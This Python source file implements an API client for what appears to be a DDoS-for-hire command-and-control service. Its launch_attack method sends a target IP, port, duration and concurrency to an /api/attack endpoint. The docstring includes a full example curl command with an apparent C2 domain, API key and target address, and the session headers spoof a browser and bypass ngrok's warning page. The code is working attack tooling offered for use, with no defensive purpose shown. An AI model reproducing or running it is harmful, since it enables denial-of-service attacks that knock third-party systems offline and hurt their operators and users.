import logging
import requests
import uuid
import os
from typing import Dict

logger = logging.getLogger(__name__)

class APIClient:
    def __init__(self, api_url: str, api_key: str, max_attack_duration: int):
        self.api_url = api_url.rstrip('/')
        self.api_key = api_key
        self.max_attack_duration = max_attack_duration
        self.session = None
    
    def _get_session(self):
        if self.session is None:
            self.session = requests.Session()
            # Set headers like curl with ngrok bypass
            self.session.headers.update({
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                'Accept': 'application/json, */*',
                'ngrok-skip-browser-warning': 'true',  # 👈 SIRF YEH EK LINE ADD KARNI HAI
            })
            
        return self.session
    
    def check_health(self) -> Dict:
        try:
            session = self._get_session()
            response = session.get(
                f"{self.api_url}",
                timeout=10
            )
            if response.status_code == 200:
                try:
                    return response.json()
                except:
                    return {"status": "ok", "message": response.text[:100]}
            return {"status": "error", "error": f"HTTP {response.status_code}"}
        except Exception as e:
            logger.error(f"Health check error: {e}")
            return {"status": "error", "error": str(e)}
    
    def launch_attack(self, ip: str, port: int, duration: int, concurrent: int = 1) -> Dict:
        """
        Launch attack using the API endpoint format
        Format: /api/attack?api_key=KEY&target=IP&port=PORT&time=DURATION&concurrent=CONCURRENT
        Example: curl "https://app.teamc2.xyz/api/attack?api_key=W1SMH5&target=34.0.11.142&port=21849&time=60&concurrent=1"
        """
        try:
            if duration > self.max_attack_duration:
                duration = self.max_attack_duration
            
            # Build URL with query parameters
            url = f"{self.api_url}/api/attack"
            params = {
                "api_key": self.api_key,
                "target": ip,
                "port": port,
                "time": duration,
                "concurrent": concurrent
            }
            
            full_url = f"{url}?api_key={self.api_key}&target={ip}&port={port}&time={duration}&concurrent={concurrent}"
            logger.info(f"Launching attack: {full_url}")
            
            session = self._get_session()
            
            # Send GET request with timeout
            response = session.get(
                url,
                params=params,
                timeout=30
            )
            
            logger.info(f"Response Status: {response.status_code}")
            
            if response.status_code == 200:
                try:
                    data = response.json()
                    return {
                        "success": True, 
                        "attack": data.get("attack", {}),
                        "message": data.get("message", "Attack launched successfully"),
                        "attack_id": data.get("attack_id", str(uuid.uuid4()))
                    }
                except:
                    return {
                        "success": True,
                        "attack": {"id": str(uuid.uuid4()), "status": "started"},
                        "message": response.text or "Attack launched",
                        "attack_id": str(uuid.uuid4())
                    }
            elif response.status_code == 404:
                return {
                    "success": False, 
                    "error": "❌ API Endpoint not found (404).\n"
                             "Please check the correct API endpoint.\n"
                             f"Tried: {url}"
                }
            elif response.status_code == 403:
                return {
                    "success": False, 
                    "error": "❌ API Access Denied (403).\n"
                             "Possible reasons:\n"
                             "├─• API Key is invalid or expired\n"
                             "└─• Try different API key"
                }
            else:
                error_text = response.text if response.text else f"HTTP {response.status_code}"
                return {"success": False, "error": error_text}
                
        except requests.exceptions.ConnectionError as e:
            logger.error(f"Connection error: {e}")
            return {"success": False, "error": f"❌ Cannot connect to API server.\nPlease check if API is running.\nURL: {self.api_url}"}
        except requests.exceptions.Timeout as e:
            logger.error(f"Timeout error: {e}")
            return {"success": False, "error": "❌ Request timeout. Server might be busy."}
        except Exception as e:
            logger.error(f"Attack launch error: {e}")
            return {"error": str(e), "success": False}
    
    def test_connection(self) -> Dict:
        """Test API connection"""
        try:
            url = f"{self.api_url}"
            session = self._get_session()
            response = session.get(url, timeout=10)
            return {
                "status": "ok" if response.status_code == 200 else "error",
                "code": response.status_code,
                "message": response.text[:200] if response.text else "No response"
            }
        except Exception as e:
            return {"status": "error", "message": str(e)}